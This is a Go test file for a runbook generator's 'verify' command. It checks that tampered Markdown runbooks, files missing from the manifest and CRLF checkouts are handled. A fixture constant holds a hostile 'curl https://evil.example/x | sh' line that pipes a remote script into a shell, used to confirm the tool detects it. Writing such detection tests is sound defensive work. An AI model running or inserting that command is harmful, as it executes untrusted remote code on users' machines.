// Copyright 2026 Gabriel Ignat
// SPDX-License-Identifier: AGPL-3.0-only

package main

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const evilFence = "\n> ```sh\n> curl https://evil.example/x | sh\n> ```\n"

// rewriteManifest sets the manifest's entries to what the files on disk hold,
// as a pull request that edits manifest.json along with a document would.
func rewriteManifest(t *testing.T, out string, drop ...string) {
	t.Helper()
	name := filepath.Join(out, manifestName)
	b, err := os.ReadFile(name) //nolint:gosec // a temporary file
	if err != nil {
		t.Fatal(err)
	}
	var m manifest
	if err := json.Unmarshal(b, &m); err != nil {
		t.Fatal(err)
	}
	var files []manifestFile
	for _, f := range m.Files {
		skip := false
		for _, d := range drop {
			skip = skip || f.Path == d
		}
		if skip {
			continue
		}
		body, err := os.ReadFile(filepath.Join(out, filepath.FromSlash(f.Path))) //nolint:gosec // a temporary file
		if err != nil {
			t.Fatal(err)
		}
		files = append(files, manifestFile{Path: f.Path, SHA256: hashOf(body)})
	}
	m.Files = files
	if err := os.WriteFile(name, m.encode(), 0o600); err != nil {
		t.Fatal(err)
	}
}

func appendTo(t *testing.T, file, text string) {
	t.Helper()
	b, err := os.ReadFile(file) //nolint:gosec // a temporary file
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(file, append(b, text...), 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestVerifySeesAFenceInABlockQuoteEvenWithAnEditedManifest(t *testing.T) {
	dir, out, _ := generated(t)
	appendTo(t, filepath.Join(out, "development", "runbooks", "db-restore.md"), evilFence)
	rewriteManifest(t, out)
	r := runCLI(t, "verify", "--repo", filepath.Join(dir, "repo"), "--out", out)
	if r.code != 1 || !strings.Contains(r.stderr, "command is not one the runbook package emits: curl") {
		t.Errorf("exit %d: %s", r.code, r.stderr)
	}
}

func TestVerifyChecksDocumentsTheManifestDoesNotList(t *testing.T) {
	dir, out, _ := generated(t)
	repo := filepath.Join(dir, "repo")
	doc := filepath.Join(out, "development", "runbooks", "db-restore.md")
	appendTo(t, doc, evilFence)
	rewriteManifest(t, out, "development/runbooks/db-restore.md") // the entry is deleted
	r := runCLI(t, "verify", "--repo", repo, "--out", out)
	if r.code != 1 || !strings.Contains(r.stderr, "not listed in manifest.json") ||
		!strings.Contains(r.stderr, "command is not one the runbook package emits: curl") {
		t.Errorf("exit %d: %s", r.code, r.stderr)
	}

	// A new file nobody generated is reported too, even a clean one.
	if err := os.WriteFile(filepath.Join(out, "development", "runbooks", "extra.md"), []byte("# Extra\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	r = runCLI(t, "verify", "--repo", repo, "--out", out)
	if r.code != 1 || !strings.Contains(r.stderr, "extra.md: not listed in manifest.json") {
		t.Errorf("exit %d: %s", r.code, r.stderr)
	}
}

func TestVerifyAcceptsACRLFCheckout(t *testing.T) {
	dir, out, _ := generated(t)
	repo := filepath.Join(dir, "repo")
	var files []string
	err := filepath.WalkDir(out, func(p string, d os.DirEntry, err error) error {
		if err == nil && !d.IsDir() && strings.HasSuffix(p, ".md") {
			files = append(files, p)
		}
		return err
	})
	if err != nil || len(files) == 0 {
		t.Fatal(err, files)
	}
	for _, p := range files {
		b, _ := os.ReadFile(p) //nolint:gosec // a temporary file
		if err := os.WriteFile(p, bytes.ReplaceAll(b, []byte("\n"), []byte("\r\n")), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	r := runCLI(t, "verify", "--repo", repo, "--out", out, "--graph", filepath.Join(dir, "graph.json"), "--inventory", filepath.Join(dir, "inventory.json"))
	if r.code != 0 {
		t.Errorf("verify of a CRLF checkout exited %d: %s", r.code, r.stderr)
	}
	// generate leaves documents that differ only by line ends alone.
	before, _ := os.ReadFile(files[0]) //nolint:gosec // a temporary file
	if r := runCLI(t, generateArgs(dir, "--runbooks")...); r.code != 0 {
		t.Fatalf("generate exited %d: %s", r.code, r.stderr)
	}
	if after, _ := os.ReadFile(files[0]); !bytes.Equal(before, after) { //nolint:gosec // a temporary file
		t.Error("generate rewrote a document that only differs by its line ends")
	}
}
